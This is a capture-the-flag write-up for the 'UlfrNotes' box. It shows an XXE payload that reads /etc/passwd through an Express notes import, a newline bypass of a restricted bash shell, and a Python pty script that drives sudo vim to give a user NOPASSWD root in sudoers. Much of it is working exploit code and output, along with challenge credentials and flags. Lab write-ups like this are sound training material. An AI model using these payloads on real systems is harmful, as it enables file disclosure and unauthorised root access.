![cover](images/ulfrnotes/cover.jpg)

## Overview

<strong>Difficulty:</strong> not listed (web + boot2root) | <strong>OS:</strong> Linux | <strong>Points:</strong> not listed

UlfrNotes is an Express notes app with an XML import. The import resolves external entities. That gives us an arbitrary file read as www-data. The read of /etc/passwd puts the SSH password for TL in a gecos field. SSH lands in a restricted shell, and the shell has a newline bug. From there, a sudo vim rule on /etc/sudoers gives root. Both flags.

## Recon

A full TCP scan (`nmap -Pn -p- --min-rate 2000 -T4 10.10.x.x`) returns SSH on 22 and the notes app on the spawn-assigned HTTP port. There is no other service.

We open the app and find a login page. The challenge notes give `admin:password` for the initial account. After login, the app has a note list. The `POST /notes` route accepts an XML body.

## Foothold: XXE in the notes import

The import route parses the XML with libxml entity resolution. Network entities come back empty because the parser runs with NONET. Local file entities work. www-data can read /etc/passwd, so we point the entity at it. The full payload is small:

```bash
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE note [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<note>
  <title>poc</title>
  <body>&xxe;</body>
</note>
```

<strong>Download:</strong> [vim_driver.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/ulfrnotes/vim_driver.py)

We log in, keep the session cookie, and post the document.

```bash
$ curl -s -X POST http://target:PORT/notes -b cookie.txt \
  -H "Content-Type: application/xml" --data @xxe.xml
... TL:x:1000:1000:n3sTc0n83k)m,...
```

<strong>Download:</strong> [xxe.xml](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/ulfrnotes/xxe.xml)

TL's gecos field is the SSH password. That is not a hash. It is the password itself: `n3sTc0n83k)m`.

The flags are not reachable this way. TL's home is mode 0700, and the app runs as www-data, so `file:///home/TL/flag.txt` is denied. The entrypoint script at `/` explains the contract. At boot it sources `/tmp/.flags` and deletes it. FLAG_USER goes to `/home/TL/flag.txt` and FLAG_ROOT goes to `/root/flag.txt`, both mode 400. We need a real shell as TL.

## Enumeration: the restricted shell

SSH as TL drops into `/usr/local/bin/tlsh`. The file is 1.1KB, and it is a bash script, not a binary. The script whitelists `ls`, `pwd`, `id` and `cat`. It scans the input with grep for `[;|&`$<>(){}]` and rejects a match. Then it runs the line through `bash -c`.

Two mistakes. The grep does not include the newline character. The whitelist only checks the first word of each line. We pass a line with `id` first, then a newline, then `cat flag.txt`. The first word passes the whitelist. The metacharacter scan sees no rejected character. `bash -c` runs both lines.

```bash
$ ssh host $'id\ncat flag.txt'
uid=1000(tl)
nestcon{ns3m_user_ecf923a72ac0}
```

Redirects, pipes and parentheses are still blocked on every line, so this is a command runner, not a full shell. It is enough for the user flag.

## Privilege Escalation: sudo vim on sudoers

sudo -l shows one rule.

```bash
(root) NOPASSWD: /usr/bin/vim /etc/sudoers
```

The rule matches the exact argv. Extra arguments fall outside the rule and are denied. We can still run the exact command. sudo is configured with use_pty, so vim gets a pty. We drive it with delayed keystrokes. The plan is to append a line that gives TL full sudo, then write and quit. vim marks /etc/sudoers [readonly], so the write needs `:wq!`.

```bash
#!/usr/bin/env python3
import os, pty, time

cmds = [b":append\r",
        b"tl ALL=(ALL:ALL) NOPASSWD: ALL\r",
        b".\r",
        b":wq!\r"]

pid, fd = pty.fork()
if pid == 0:
    os.execvp("ssh", ["ssh", "-tt", "TL@TARGET", "sudo /usr/bin/vim /etc/sudoers"])
for c in cmds:
    time.sleep(1)
    os.write(fd, c)
time.sleep(2)
os.write(fd, b"exit\r")
time.sleep(1)
os.waitpid(pid, 0)
```

The delays matter. With less than a second between keys, vim can miss the append command. A crashed session leaves `/etc/.sudoers.swp`. The next run shows the E325 recovery warning, but it is only a warning. After the write, TL is in sudoers with NOPASSWD.

```bash
$ sudo cat /root/flag.txt
nestcon{ns3m_root_8284e9e3dc8e}
```

Both flags. The app directory is `/opt/ns3m` and runs as www-data, which explains the XXE visibility limits.

## Attack chain

```bash
nmap --> 22 SSH + notes app
  |
  v
login admin:password --> POST /notes parses XML with libxml entities
  |
  v
XXE file:///etc/passwd --> TL gecos = n3sTc0n83k)m
  |
  v
SSH as TL --> /usr/local/bin/tlsh
  |
  v
newline bypass: id\ncat flag.txt --> user flag
  |
  v
sudo -l --> (root) NOPASSWD: /usr/bin/vim /etc/sudoers
  |
  v
pty driver: :append tl ALL=(ALL:ALL) NOPASSWD: ALL, :wq!
  |
  v
sudo cat /root/flag.txt --> root flag
```
